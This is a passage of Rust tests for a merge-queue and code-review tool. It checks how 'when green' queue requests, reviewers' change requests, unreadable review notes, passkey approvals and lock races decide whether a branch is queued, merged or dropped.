    assert_eq!(git::resolve(&f.bare, MAIN).unwrap().as_deref(), Some(main.as_str()), "nothing merged without the front's own pass");
    let a_e = f.entry(a);
    assert!(a_e.open() && a_e.state == "rebased", "{a_e:?}");
    assert_eq!(a_e.sha.as_deref(), Some(a_cand.as_str()));
    assert_eq!(f.spooled(&a_cand), 1, "the front gets a run of its own candidate");
    let b_e = f.entry(b);
    assert_eq!(b_e.state, "dropped", "{b_e:?}");
    assert!(b_e.why.contains("top cannot land either"), "{}", b_e.why);
}

#[test]
fn unreadable_reviews_in_the_middle_with_a_front_without_its_own_pass_merge_nothing_and_run_the_front() {
    // mf-bi3l review: unreadable middle reviews block the top's covering pass for a front with no
    // pass of its own too; nothing merges and the front is run on its own candidate.
    let f = reviewer_fixture();
    let a = "agent/mf-bi-unread-a";
    let b = "agent/mf-bi-unread-b";
    f.commit(a, Some("main"), "unread-a1.txt");
    let a_head = f.commit_file(a, None, "unread-a2.txt", "two\n");
    f.forge.review_with_queue(&rev1(), "r", a, "approve", None, true).unwrap();
    f.queue(a);
    let b_head = queued_approved(&f, b, "unread-b.txt");
    step(&f.forge).unwrap();
    let a_cand = f.entry(a).sha.unwrap();
    assert_ne!(a_cand, a_head);
    assert_eq!(f.spooled(&a_cand), 0);
    let b_cand = f.entry(b).sha.unwrap();
    candidate_note(&f, &b_cand, "pass", 111, pass_job());
    let main = git::resolve(&f.bare, MAIN).unwrap().unwrap();
    let marker = f.git(&["--git-dir", f.bare.to_str().unwrap(), "rev-parse", crate::review::MIGRATED]);
    f.git(&["--git-dir", f.bare.to_str().unwrap(), "update-ref", "-d", crate::review::MIGRATED]);
    f.git(&[
        "--git-dir",
        f.bare.to_str().unwrap(),
        "notes",
        "--ref=refs/notes/review",
        "add",
        "-f",
        "-m",
        "not json",
        &b_head,
    ]);
    step(&f.forge).unwrap();
    assert_eq!(git::resolve(&f.bare, MAIN).unwrap().as_deref(), Some(main.as_str()), "nothing merged on unreadable reviews");
    let a_e = f.entry(a);
    assert!(a_e.open() && a_e.state == "rebased", "{a_e:?}");
    assert_eq!(f.spooled(&a_cand), 1, "the front gets a run of its own candidate");
    let b_e = f.entry(b);
    assert!(b_e.open() && b_e.state == "rebased", "{b_e:?}");
    assert!(b_e.why.contains("reviews"), "{}", b_e.why);
    let _ = marker;
}

#[test]
fn a_changes_drop_at_the_front_with_a_failed_run_of_its_own_is_dropped_once_and_is_no_bad_verdict() {
    // mf-bi3l review: once the front is dropped for changes, drop_failed_front must not take the
    // same entry from chain[merged..], drop it again and record a failed batch verdict.
    let f = reviewer_fixture();
    let b = "agent/mf-bi-double-drop";
    let c = "agent/mf-bi-double-top";
    let b_head = queued_approved(&f, b, "double-b.txt");
    queued_approved(&f, c, "double-c.txt");
    step(&f.forge).unwrap();
    let b_cand = f.entry(b).sha.unwrap();
    assert_eq!(b_cand, b_head);
    let c_cand = f.entry(c).sha.unwrap();
    f.note_on(&b_cand, &format!("refs/heads/{b}"), "fail", 120, "2999-01-01T00:00:00Z");
    candidate_note(&f, &c_cand, "pass", 121, pass_job());
    let main = git::resolve(&f.bare, MAIN).unwrap().unwrap();
    f.forge
        .review_with_queue(&rev1(), "r", b, "changes", Some("drop once".into()), true)
        .unwrap();
    step(&f.forge).unwrap();
    let b_e = f.entry(b);
    assert_eq!(b_e.state, "dropped", "{b_e:?}");
    assert!(b_e.why.contains("drop once"), "{}", b_e.why);
    assert_eq!(git::resolve(&f.bare, MAIN).unwrap().as_deref(), Some(main.as_str()));
    let audit = f.forge.audit_show("r").unwrap();
    let drops: Vec<&serde_json::Value> = audit["lines"]
        .as_array()
        .unwrap()
        .iter()
        .filter(|l| l["event"] == "merge_queue_drop" && l["ref"] == format!("refs/heads/{b}"))
        .collect();
    assert_eq!(drops.len(), 1, "the entry is dropped once, not twice: {drops:?}");
    assert!(drops[0]["why"].as_str().unwrap_or("").contains("drop once"), "{drops:?}");
    let s = load_batch_size(&f.forge, "r").unwrap();
    close(s.seen, 20.0);
    close(s.bad, 2.0);
    let weights: i64 = db(&f.forge)
        .unwrap()
        .query_row("SELECT COUNT(*) FROM queue_drop_weight WHERE repo = 'r' AND head = ?1", [&b_head], |r| r.get(0))
        .unwrap();
    assert_eq!(weights, 0, "a changes drop is no failed batch verdict");
}

fn lapsed_notices(
    got: &std::sync::Arc<std::sync::Mutex<Vec<serde_json::Value>>>,
    n: usize,
) -> Vec<serde_json::Value> {
    let deadline = std::time::Instant::now() + Duration::from_secs(30);
    loop {
        let seen: Vec<serde_json::Value> = got
            .lock()
            .unwrap()
            .iter()
            .filter(|m| m["body"]["kind"] == "when_green_lapsed")
            .cloned()
            .collect();
        if seen.len() >= n {
            return seen;
        }
        assert!(
            std::time::Instant::now() < deadline,
            "only {} when_green_lapsed message(s): {seen:?}",
            seen.len()
        );
        std::thread::sleep(Duration::from_millis(50));
    }
}

#[test]
fn a_changes_after_a_when_green_request_stops_it_before_queueing() {
    // mf-bi3l review: reviewer approves while its CI runs (a --when-green request), then says
    // changes on that head after the request; when CI goes green the request lapses instead of
    // queueing the branch against a standing changes.
    let branch = "agent/mf-wg-same-rev";
    let (f, got) = changes_notice_fixture(branch);
    let full = format!("refs/heads/{branch}");
    let head = f.commit(branch, Some("main"), "wg-same-rev");
    f.forge.review(&rev1(), "r", branch, "approve", None).unwrap();
    assert_eq!(when_green_requests(&f.forge).unwrap().len(), 1, "approval recorded the request");
    f.forge
        .review_with_queue(
            &rev1(),
            "r",
            branch,
            "changes",
            Some("first line of changes\nsecond line".into()),
            true,
        )
        .unwrap();
    f.note_on(&head, &full, "pass", 41, "2999-01-01T00:00:00Z");
    assert!(
        when_green_ci(&f.forge, "r", &full, &head, "pass").unwrap().is_none(),
        "changes after the request stopped queueing"
    );
    assert!(when_green_requests(&f.forge).unwrap().is_empty(), "the request lapsed");
    assert!(load(&f.forge).unwrap().is_empty(), "nothing was queued");
    let sent = lapsed_notices(&got, 1);
    let body = &sent[0]["body"];
    let why = body["why"].as_str().unwrap_or("");
    assert_eq!(
        (sent[0]["to"].as_str(), body["kind"].as_str(), body["sha"].as_str()),
        (
            Some("spiffe://t/z/wicket-review/a/rev1"),
            Some("when_green_lapsed"),
            Some(head.as_str())
        ),
        "{sent:?}"
    );
    assert!(
        why.contains("rev1") && why.contains("first line of changes") && !why.contains("second line"),
        "the notice names the reviewer and the first line of the comment: {body}"
    );
    let _ = when_green_ci(&f.forge, "r", &full, &head, "pass").unwrap();
    sweep_when_green_all(&f.forge).unwrap();
    std::thread::sleep(Duration::from_millis(250));
    assert_eq!(lapsed_notices(&got, 1).len(), 1, "told once: {:?}", got.lock().unwrap());
}

#[test]
fn another_reviewers_changes_stops_a_when_green_request_before_queueing() {
    // mf-bi3l review: any counting reviewer's changes after the request stops it, not only the
    // approver's.
    let f = two_reviewer_fixture();
    let branch = "agent/mf-wg-other-rev";
    let full = format!("refs/heads/{branch}");
    let head = f.commit(branch, Some("main"), "wg-other-rev");
    let (_, pending) = add_when_green(&f.forge, &f.owner, "r", &[branch.to_string()]).unwrap();
    assert_eq!(pending.len(), 1, "the owner's request is waiting");
    let rev2 = Principal { agent: Some("rev2".into()), ..rev1() };
    f.forge
        .review_with_queue(&rev2, "r", branch, "changes", Some("rev2 says no".into()), true)
        .unwrap();
    f.note_on(&head, &full, "pass", 42, "2999-01-01T00:00:00Z");
    assert!(
        when_green_ci(&f.forge, "r", &full, &head, "pass").unwrap().is_none(),
        "another reviewer's changes stopped queueing"
    );
    assert!(when_green_requests(&f.forge).unwrap().is_empty(), "the request lapsed");
    assert!(load(&f.forge).unwrap().is_empty(), "nothing was queued");
}

#[test]
fn a_same_reviewers_later_approval_before_green_lets_the_when_green_request_queue() {
    // mf-bi3l review: the same reviewer's approval after its changes, before CI is green, clears
    // them; the request continues as if nothing happened.
    let f = reviewer_fixture();
    let branch = "agent/mf-wg-approve-again";
    let full = format!("refs/heads/{branch}");
    let head = f.commit(branch, Some("main"), "wg-approve-again");
    f.forge.review(&rev1(), "r", branch, "approve", None).unwrap();
    let (_, pending) = add_when_green(&f.forge, &f.owner, "r", &[branch.to_string()]).unwrap();
    assert_eq!(pending.len(), 1);
    f.forge
        .review_with_queue(&rev1(), "r", branch, "changes", Some("fix it".into()), true)
        .unwrap();
    f.forge.review(&rev1(), "r", branch, "approve", None).unwrap();
    f.note_on(&head, &full, "pass", 43, "2999-01-01T00:00:00Z");
    let queued = when_green_ci(&f.forge, "r", &full, &head, "pass").unwrap().expect("the request queues the approved head");
    assert_eq!((queued.state.as_str(), queued.sha.as_deref()), ("queued", Some(head.as_str())), "{queued:?}");
    assert!(when_green_requests(&f.forge).unwrap().is_empty());
}

#[test]
fn a_changes_before_an_owners_when_green_request_stays_accepted() {
    // mf-bi3l review: a changes already standing when the owner asked to queue when green was
    // known to the queuer; the request queues on green.
    let f = reviewer_fixture();
    let branch = "agent/mf-wg-old-changes";
    let full = format!("refs/heads/{branch}");
    let head = f.commit(branch, Some("main"), "wg-old-changes");
    f.forge
        .review_with_queue(&rev1(), "r", branch, "changes", Some("old issue".into()), true)
        .unwrap();
    add_when_green(&f.forge, &f.owner, "r", &[branch.to_string()]).unwrap();
    f.note_on(&head, &full, "pass", 44, "2999-01-01T00:00:00Z");
    let queued = when_green_ci(&f.forge, "r", &full, &head, "pass").unwrap().expect("the owner's request queues on green");
    assert_eq!((queued.state.as_str(), queued.sha.as_deref()), ("queued", Some(head.as_str())), "{queued:?}");
}

#[test]
fn unreadable_reviews_leave_a_when_green_request_for_the_next_try() {
    // mf-bi3l review: unreadable reviews never queue on a guess and never take the request; it
    // stays and queues once they can be read again.
    let f = reviewer_fixture();
    let branch = "agent/mf-wg-unread";
    let full = format!("refs/heads/{branch}");
    let head = f.commit(branch, Some("main"), "wg-unread");
    f.forge
        .review_with_queue(&rev1(), "r", branch, "approve", None, true)
        .unwrap();
    let (_, pending) = add_when_green(&f.forge, &f.owner, "r", &[branch.to_string()]).unwrap();
    assert_eq!(pending.len(), 1);
    f.note_on(&head, &full, "pass", 45, "2999-01-01T00:00:00Z");
    let marker = f.git(&["--git-dir", f.bare.to_str().unwrap(), "rev-parse", crate::review::MIGRATED]);
    f.git(&["--git-dir", f.bare.to_str().unwrap(), "update-ref", "-d", crate::review::MIGRATED]);
    f.git(&[
        "--git-dir",
        f.bare.to_str().unwrap(),
        "notes",
        "--ref=refs/notes/review",
        "add",
        "-f",
        "-m",
        "not json",
        &head,
    ]);
    let unreadable_logs = || -> i64 {
        db(&f.forge)
            .unwrap()
            .query_row("SELECT COUNT(*) FROM when_green_unreadable WHERE repo = 'r'", [], |r| r.get(0))
            .unwrap()
    };
    assert!(
        when_green_ci(&f.forge, "r", &full, &head, "pass").unwrap().is_none(),
        "nothing queued on unreadable reviews"
    );
    assert_eq!(unreadable_logs(), 1, "the first unreadable state is logged once");
    assert_eq!(when_green_requests(&f.forge).unwrap().len(), 1, "the request stays for the next try");
    assert!(load(&f.forge).unwrap().is_empty());
    // The 3-second sweep and a repeated CI event must not log the same state again.
    sweep_when_green_all(&f.forge).unwrap();
    sweep_when_green_all(&f.forge).unwrap();
    assert!(when_green_ci(&f.forge, "r", &full, &head, "pass").unwrap().is_none());
    assert_eq!(unreadable_logs(), 1, "the unreadable state is logged once, not every sweep");
    assert_eq!(when_green_requests(&f.forge).unwrap().len(), 1, "the request still waits");
    f.git(&["--git-dir", f.bare.to_str().unwrap(), "update-ref", crate::review::MIGRATED, &marker]);
    let queued = when_green_ci(&f.forge, "r", &full, &head, "pass").unwrap().expect("once readable it queues");
    assert_eq!((queued.state.as_str(), queued.sha.as_deref()), ("queued", Some(head.as_str())), "{queued:?}");
    assert!(when_green_requests(&f.forge).unwrap().is_empty());
    assert_eq!(unreadable_logs(), 0, "the unreadable-log row is deleted with the request");
}

#[test]
fn when_green_unreadable_log_rows_are_deleted_when_a_request_lapses_or_is_replaced() {
    // mf-bi3l round 5: log dedupe rows follow the request, never outliving a replaced or lapsed one.
    let f = reviewer_fixture();
    let branch = "agent/mf-wg-log-cleanup";
    let full = format!("refs/heads/{branch}");
    f.commit(branch, Some("main"), "wg-log-cleanup-1");
    add_when_green(&f.forge, &f.owner, "r", &[branch.to_string()]).unwrap();
    let req = when_green_for(&f.forge, "r", &full).unwrap().unwrap();
    let log_row = |sha: &str, at: &str| {
        db(&f.forge)
            .unwrap()
            .execute(
                "INSERT INTO when_green_unreadable (repo, git_ref, sha, at) VALUES ('r', ?1, ?2, ?3)",
                rusqlite::params![&full, sha, at],
            )
            .unwrap();
    };
    let rows = || -> i64 {
        db(&f.forge)
            .unwrap()
            .query_row(
                "SELECT COUNT(*) FROM when_green_unreadable WHERE repo = 'r' AND git_ref = ?1",
                [&full],
                |r| r.get(0),
            )
            .unwrap()
    };
    // Replacing the request's head/state prunes the old state's row.
    log_row(&req.sha, &req.at);
    let head2 = f.commit_file(branch, None, "next.txt", "next
");
    let w2 = WhenGreen {
        repo: "r".into(),
        git_ref: full.clone(),
        sha: head2.clone(),
        by: "alex".into(),
        on_behalf_of: None,
        at: crate::base::now(),
        seen: Some(ReviewMark { sha: head2.clone(), seen: 0 }),
    };
    record_when_green(&f.forge, &w2).unwrap();
    assert_eq!(rows(), 0, "a replaced request deletes its old log row");
    // Lapsing/taking the request clears the current state's row too.
    log_row(&head2, &w2.at);
    assert!(when_green_ci(&f.forge, "r", &full, &head2, "fail").unwrap().is_none());
    assert!(when_green_requests(&f.forge).unwrap().is_empty(), "the request lapsed");
    assert_eq!(rows(), 0, "a lapsed request deletes its log row");
}

#[test]
fn the_queue_reads_sweep_stops_a_when_green_request_with_changes_after_it() {
    // mf-bi3l review: the sweep path (queue read applying a concluded run) checks changes too.
    let f = reviewer_fixture();
    let branch = "agent/mf-wg-sweep";
    let full = format!("refs/heads/{branch}");
    let head = f.commit(branch, Some("main"), "wg-sweep");
    add_when_green(&f.forge, &f.owner, "r", &[branch.to_string()]).unwrap();
    f.forge
        .review_with_queue(&rev1(), "r", branch, "changes", Some("sweep says no".into()), true)
        .unwrap();
    f.note_on(&head, &full, "pass", 46, "2999-01-01T00:00:00Z");
    read_queue_until_when_green_applied(&f.forge);
    assert!(when_green_requests(&f.forge).unwrap().is_empty(), "the sweep lapsed the request");
    assert!(load(&f.forge).unwrap().is_empty(), "the sweep queued nothing");
}

#[test]
fn a_when_green_request_waiting_for_a_passkey_stops_on_changes_after_it() {
    // mf-bi3l review: the passkey wait before queueing checks changes too, rather than waiting
    // forever on a request whose head already has a counting changes.
    let f = fx();
    let (head, _) = human_only_branch(&f);
    let full = "refs/heads/agent/human";
    let (added, pending) = add_when_green(&f.forge, &f.owner, "r", &["agent/human".to_string()]).unwrap();
    assert!(added.is_empty() && pending.len() == 1 && pending[0].sha == head);
    f.forge
        .review_with_queue(&f.owner, "r", "agent/human", "changes", Some("passkey wait says no".into()), true)
        .unwrap();
    sweep_when_green_all(&f.forge).unwrap();
    assert!(when_green_requests(&f.forge).unwrap().is_empty(), "the request lapsed while held for its passkey");
    assert!(load(&f.forge).unwrap().iter().all(|e| e.git_ref != full), "nothing queued");
}

#[test]
fn a_legacy_entry_without_a_review_mark_keeps_the_old_heads_changes_when_it_moves() {
    // mf-bi3l review: an entry queued before review marks existed (no queue_review_seen row) has
    // no old-head mark; moving it to a same-patch head must still carry changes on the old head
    // (timestamp fallback to when it was queued).
    let f = reviewer_fixture();
    let branch = "agent/mf-wg-legacy-mark";
    let h1 = queued_approved(&f, branch, "wg-legacy-mark");
    {
        let c = db(&f.forge).unwrap();
        c.execute("DELETE FROM queue_review_seen", []).unwrap();
    }
    f.forge
        .review_with_queue(&rev1(), "r", branch, "changes", Some("legacy old head no".into()), true)
        .unwrap();
    f.commit_file("main", Some("main"), "main-legacy-mark", "moved\n");
    let h2 = rebase_onto_main(&f, branch);
    assert_ne!(h2, h1);
    step(&f.forge).unwrap();
    let e = f.entry(branch);
    assert_eq!(e.state, "dropped", "{e:?}");
    assert!(e.why.contains("rev1") && e.why.contains("legacy old head no"), "{}", e.why);
}

#[test]
fn an_approval_after_a_when_green_request_lapsed_queues_the_approved_green_branch() {
    // mf-bi3l review: once the request lapsed on changes, a later approval by that reviewer on a
    // green head still queues it as an approved green branch does today.
    let f = reviewer_fixture();
    let branch = "agent/mf-wg-after-lapse";
    let full = format!("refs/heads/{branch}");
    let head = f.commit(branch, Some("main"), "wg-after-lapse");
    add_when_green(&f.forge, &f.owner, "r", &[branch.to_string()]).unwrap();
    f.forge
        .review_with_queue(&rev1(), "r", branch, "changes", Some("fix then ask again".into()), true)
        .unwrap();
    f.note_on(&head, &full, "pass", 48, "2999-01-01T00:00:00Z");
    assert!(when_green_ci(&f.forge, "r", &full, &head, "pass").unwrap().is_none());
    assert!(when_green_requests(&f.forge).unwrap().is_empty());
    f.forge.review(&rev1(), "r", branch, "approve", None).unwrap();
    let e = f.entry(branch);
    assert_eq!((e.state.as_str(), e.sha.as_deref()), ("queued", Some(head.as_str())), "{e:?}");
}

#[test]
fn the_mark_recorded_when_a_when_green_request_queues_is_the_checks_review_count() {
    // mf-bi3l review: a changes landing between the gate's read and the mark must not be hidden:
    // add_locked records the count supplied by the check's read, not a fresh count that includes it.
    let f = reviewer_fixture();
    let branch = "agent/mf-wg-mark-same-read";
    let full = format!("refs/heads/{branch}");
    let head = f.commit(branch, Some("main"), "wg-mark-same-read");
    f.note_on(&head, &full, "pass", 49, "2999-01-01T00:00:00Z");
    f.forge
        .review_with_queue(&rev1(), "r", branch, "changes", Some("landed after the gate".into()), true)
        .unwrap();
    let mut marks = std::collections::HashMap::new();
    marks.insert(full.clone(), Some(ReviewMark { sha: head.clone(), seen: 0 }));
    let g = FILE.lock().unwrap();
    let (mut added, _) = add_locked(
        &g,
        &f.forge,
        "r",
        &[branch.to_string()],
        false,
        &f.owner.actor(),
        None,
        false,
        Some(&marks),
        None,
        None,
    )
    .unwrap();
    drop(g);
    let e = added.pop().expect("queued");
    assert_eq!(e.state, "queued", "{e:?}");
    let mark: i64 = db(&f.forge)
        .unwrap()
        .query_row(
            "SELECT seen FROM queue_review_seen WHERE entry = ?1 AND head = ?2",
            rusqlite::params![e.id, head],
            |r| r.get(0),
        )
        .unwrap();
    assert_eq!(mark, 0, "the mark is the check's count, not a fresh read");
    step(&f.forge).unwrap();
    let e = f.entry(branch);
    assert_eq!(e.state, "dropped", "the later changes lies above the mark: {e:?}");
    assert!(e.why.contains("landed after the gate"), "{}", e.why);
}

/// The heads whose when-green check has read its reviews and is about to queue them.
static CHECKED: std::sync::Mutex<std::collections::BTreeSet<String>> = std::sync::Mutex::new(std::collections::BTreeSet::new());

pub(super) fn note_when_green_checked(sha: &str) {
    CHECKED.lock().unwrap().insert(sha.to_string());
}

type Between = Box<dyn FnOnce()>;

thread_local! {
    /// Run once by this thread's `take_when_green`, after its read and before its write.
    static BETWEEN: std::cell::RefCell<Option<Between>> = const { std::cell::RefCell::new(None) };
}

pub(super) fn between_read_and_write() {
    if let Some(run) = BETWEEN.take() {
        run();
    }
}

#[test]
fn a_write_by_another_connection_cant_come_between_read_and_writes_read_and_write() {
    // mf-xhe0: in a deferred transaction that write succeeded, and the request's delete was then
    // refused at once with "database is locked", as the ci-evidence thread's writes did.
    let f = fx();
    let sha = f.commit("agent/wg", Some("main"), "wg");
    add_when_green(&f.forge, &f.owner, "r", &["agent/wg".to_string()]).unwrap();
    let other = crate::store::open(&f.forge.root.dir).unwrap();
    // No waiting for the lock: it is held by this very thread.
    other.busy_timeout(Duration::ZERO).unwrap();
    let wrote = std::rc::Rc::new(std::cell::Cell::new(None));
    let seen = wrote.clone();
    BETWEEN.set(Some(Box::new(move || {
        seen.set(Some(crate::store::identity_set(&other, "alex", crate::wake::WICKET, "spiffe://t/z/a/a/alex").is_ok()));
    })));
    let taken = take_when_green(&f.forge, "r", "refs/heads/agent/wg", &sha).unwrap();
    assert!(taken.is_some(), "the request was taken");
    assert_eq!(wrote.get(), Some(false), "the other connection's write waits for the take");
}

#[test]
fn a_write_by_another_connection_cant_come_between_appending_a_review_heads_read_and_write() {
    // mf-xhe0: in a deferred transaction that write succeeded, and the head's insert was then
    // refused at once with "database is locked", so the mark was lost.
    let f = fx();
    let other = crate::store::open(&f.forge.root.dir).unwrap();
    // No waiting for the lock: it is held by this very thread.
    other.busy_timeout(Duration::ZERO).unwrap();
    let wrote = std::rc::Rc::new(std::cell::Cell::new(None));
    let seen = wrote.clone();
    BETWEEN.set(Some(Box::new(move || {
        seen.set(Some(crate::store::identity_set(&other, "alex", crate::wake::WICKET, "spiffe://t/z/a/a/alex").is_ok()));
    })));
    append_review_head(&f.forge, 1, Some("old"), "new");
    assert_eq!(review_heads(&f.forge, 1).unwrap(), [("old".to_string(), -1), ("new".to_string(), 0)], "both heads are recorded");
    assert_eq!(wrote.get(), Some(false), "the other connection's write waits for the append");
}

#[test]
fn a_when_green_request_is_taken_only_under_the_queues_lock() {
    // mf-elq1: between its row going and its entry being written, the branch must not look held
    // by nothing to the sweep of passkey requests.
    let f = fx();
    let branch = "agent/mf-wg-taken-under-file";
    let full = format!("refs/heads/{branch}");
    let head = f.commit(branch, Some("main"), "wg-under-file");
    add_when_green(&f.forge, &f.owner, "r", &[branch.to_string()]).unwrap();
    f.note_on(&head, &full, "pass", 50, "2999-01-01T00:00:00Z");
    let g = FILE.lock().unwrap();
    let forge = f.forge.clone();
    let t = {
        let (full, head) = (full.clone(), head.clone());
        std::thread::spawn(move || when_green_ci(&forge, "r", &full, &head, "pass"))
    };
    let deadline = std::time::Instant::now() + Duration::from_secs(30);
    while !CHECKED.lock().unwrap().contains(&head) {
        assert!(std::time::Instant::now() < deadline, "the check never read the reviews");
        std::thread::sleep(Duration::from_millis(10));
    }
    std::thread::sleep(Duration::from_millis(500));
    assert!(when_green_for(&f.forge, "r", &full).unwrap().is_some(), "not taken while the lock is another's");
    drop(g);
    t.join().unwrap().unwrap().expect("queued");
    assert!(when_green_for(&f.forge, "r", &full).unwrap().is_none());
}

#[test]
fn a_change_between_the_when_green_check_and_the_insert_stays_above_the_mark() {
    // mf-bi3l review: hold FILE so a change lands after the check read and before add_locked runs;
    // the entry's mark must stay the check's count, so the step stops the entry instead of merging.
    let f = reviewer_fixture();
    let branch = "agent/mf-wg-between-read-insert";
    let full = format!("refs/heads/{branch}");
    let head = f.commit(branch, Some("main"), "wg-between");
    add_when_green(&f.forge, &f.owner, "r", &[branch.to_string()]).unwrap();
    f.note_on(&head, &full, "pass", 50, "2999-01-01T00:00:00Z");
    let g = FILE.lock().unwrap();
    let forge = f.forge.clone();
    let t = {
        let full = full.clone();
        let head = head.clone();
        std::thread::spawn(move || when_green_ci(&forge, "r", &full, &head, "pass"))
    };
    let deadline = std::time::Instant::now() + Duration::from_secs(30);
    while !CHECKED.lock().unwrap().contains(&head) {
        assert!(std::time::Instant::now() < deadline, "the check never read the reviews");
        std::thread::sleep(Duration::from_millis(10));
    }
    f.forge
        .review_with_queue(&rev1(), "r", branch, "changes", Some("between check and insert".into()), true)
        .unwrap();
    drop(g);
    let queued = t.join().unwrap().unwrap().expect("the request queued on the check's clear result");
    assert_eq!(queued.state, "queued", "{queued:?}");
    step(&f.forge).unwrap();
    let e = f.entry(branch);
    assert_eq!(e.state, "dropped", "the change lies above the mark: {e:?}");
    assert!(e.why.contains("between check and insert"), "{}", e.why);
}

#[test]
fn another_reviewers_approval_of_a_when_green_head_leaves_the_earlier_changes_standing() {
    // mf-bi3l review: another reviewer's later approval records no new request and does not
    // rebase the request's review count; the first reviewer's changes still stops queueing.
    let f = two_reviewer_fixture();
    let branch = "agent/mf-wg-other-approve";
    let full = format!("refs/heads/{branch}");
    let head = f.commit(branch, Some("main"), "wg-other-approve");
    let rev2 = Principal { agent: Some("rev2".into()), ..rev1() };
    f.forge.review(&rev1(), "r", branch, "approve", None).unwrap();
    assert_eq!(when_green_requests(&f.forge).unwrap().len(), 1);
    f.forge
        .review_with_queue(&rev1(), "r", branch, "changes", Some("rev1 still says no".into()), true)
        .unwrap();
    f.forge.review(&rev2, "r", branch, "approve", None).unwrap();
    f.note_on(&head, &full, "pass", 51, "2999-01-01T00:00:00Z");
    assert!(
        when_green_ci(&f.forge, "r", &full, &head, "pass").unwrap().is_none(),
        "rev2's approval did not clear rev1's changes"
    );
    assert!(when_green_requests(&f.forge).unwrap().is_empty(), "the request lapsed");
    assert!(load(&f.forge).unwrap().is_empty(), "nothing was queued");
}

#[test]
fn a_change_between_the_passkey_check_and_its_request_stops_the_branch_after_the_passkey() {
    // mf-bi3l round 4: the passkey arm of rebuild_open_candidates must take the review count from
    // queued_changes' own read, not a fresh count after ask_passkey; a change landing in between
    // must stop the branch once the passkey is signed.
    let f = fx();
    f.commit_file("main", Some("main"), crate::repoconf::PATH, "reviewers = [\"rev1\"]\n");
    let (head, _) = human_only_branch(&f);
    let branch = "agent/human";
    let full = "refs/heads/agent/human";
    add(&f.forge, &f.owner, "r", &[branch.to_string()], false).unwrap_err();
    passkey_approved(&f, full, &head);
    let (added, _) = add(&f.forge, &f.owner, "r", &[branch.to_string()], false).map(|a| (a, ())).unwrap();
    assert_eq!(added.len(), 1, "the approved protected branch queued");
    let head2 = f.commit_file(branch, None, ".mf/workflows/build.yml", "name: build\njobs: {}\n");
    crate::store::set_merger_head(&crate::store::open(&f.forge.root.dir).unwrap(), "r", full, &head2).unwrap();
    f.note_on(&head2, full, "pass", 52, "2999-01-01T00:00:00Z");
    let d = tempfile::tempdir().unwrap();
    let entered = d.path().join("entered");
    let release = d.path().join("release");
    let _stall = crate::git_reads::tests::stall_readers_on_contents_of(&f.bare, crate::policy::PATH, &entered, &release);
    let forge = f.forge.clone();
    let (e2, r2) = (entered.clone(), release.clone());
    let rev = std::thread::spawn(move || {
        let deadline = std::time::Instant::now() + Duration::from_secs(30);
        while !e2.exists() {
            assert!(std::time::Instant::now() < deadline, "step never reached the passkey check");
            std::thread::sleep(Duration::from_millis(10));
        }
        forge
            .review_with_queue(&rev1(), "r", branch, "changes", Some("landed while the passkey was asked".into()), true)
            .unwrap();
        std::fs::write(&r2, b"go").unwrap();
    });
    step(&f.forge).unwrap();
    rev.join().unwrap();
    let reqs = when_green_requests(&f.forge).unwrap();
    assert_eq!(reqs.len(), 1, "the moved head's request was recorded: {reqs:?}");
    assert_eq!(
        (reqs[0].sha.as_str(), when_green_mark(&reqs[0])),
        (head2.as_str(), Some((head2.as_str(), 0))),
        "mark from the check's read: {reqs:?}"
    );
    passkey_approved(&f, full, &head2);
    sweep_when_green_all(&f.forge).unwrap();
    assert!(when_green_requests(&f.forge).unwrap().is_empty(), "the changes lapsed the request");
    let entries = load(&f.forge).unwrap();
    assert!(entries.iter().all(|e| e.git_ref != full || e.state == "dropped"), "nothing queued after the passkey: {entries:?}");
}

#[test]
fn a_change_between_the_written_approval_and_its_request_stops_the_branch() {
    // mf-bi3l round 5: approve's mark must be the approval's own place in the list; a changes
    // written after the approval but before add_when_green records the request is after it and
    // must stop the branch.
    let f = two_reviewer_fixture();
    let branch = "agent/mf-wg-approval-window";
    let full = format!("refs/heads/{branch}");
    let head = f.commit(branch, Some("main"), "wg-approval-window");
    let rev2 = Principal { agent: Some("rev2".into()), ..rev1() };
    let g = FILE.lock().unwrap();
    let forge = f.forge.clone();
    let t = std::thread::spawn(move || forge.review(&rev1(), "r", branch, "approve", None));
    let deadline = std::time::Instant::now() + Duration::from_secs(30);
    loop {
        let reviews = f.forge.reviews(&f.bare, &head).unwrap();
        if reviews.iter().any(|r| r.actor == "rev1" && r.verdict == "approve") {
            break;
        }
        assert!(std::time::Instant::now() < deadline, "the approval was not written");
        std::thread::sleep(Duration::from_millis(10));
    }
    // The approval thread is held before add_when_green (FILE); another reviewer says changes.
    f.forge
        .review_with_queue(&rev2, "r", branch, "changes", Some("after the written approval".into()), true)
        .unwrap();
    drop(g);
    t.join().unwrap().unwrap();
    let reqs = when_green_requests(&f.forge).unwrap();
    assert_eq!(reqs.len(), 1, "the approval recorded a request: {reqs:?}");
    assert_eq!(
        (reqs[0].sha.as_str(), when_green_mark(&reqs[0])),
        (head.as_str(), Some((head.as_str(), 1))),
        "the mark is the approval's own place: {reqs:?}"
    );
    f.note_on(&head, &full, "pass", 53, "2999-01-01T00:00:00Z");
    assert!(
        when_green_ci(&f.forge, "r", &full, &head, "pass").unwrap().is_none(),
        "the changes after the approval stopped queueing"
    );
    assert!(when_green_requests(&f.forge).unwrap().is_empty(), "the request lapsed");
    assert!(load(&f.forge).unwrap().is_empty(), "nothing was queued");
}

/// Approvals that delay `ask` until a test has written another review during merge_with.
struct PauseOnAsk<'a> {
    inner: crate::approvals::MfApprovals<'a>,
    entered: std::sync::Arc<std::sync::atomic::AtomicBool>,
    release: std::sync::Arc<std::sync::atomic::AtomicBool>,
}

impl crate::approvals::Approvals for PauseOnAsk<'_> {
    fn capabilities() -> crate::adapters::Capabilities
    where
        Self: Sized,
    {
        crate::adapters::Capabilities {
            proof: true,
            ..Default::default()
        }
    }

    fn ask(&self, action: &crate::approvals::Action) -> crate::base::Result<crate::approvals::Ask> {
        use std::sync::atomic::Ordering::SeqCst;
        self.entered.store(true, SeqCst);
        let deadline = std::time::Instant::now() + Duration::from_secs(30);
        while !self.release.load(SeqCst) {
            assert!(std::time::Instant::now() < deadline, "the test never released approvals.ask");
            std::thread::sleep(Duration::from_millis(10));
        }
        self.inner.ask(action)
    }

    fn signable(&self, action: &str) -> crate::approvals::Signable {
        self.inner.signable(action)
    }

    fn state(&self, ask: &crate::approvals::Ask) -> crate::base::Result<crate::approvals::Approval> {
        self.inner.state(ask)
    }

    fn approved_starting(&self, user: &str, prefix: &str) -> crate::base::Result<Vec<(String, String)>> {
        self.inner.approved_starting(user, prefix)
    }
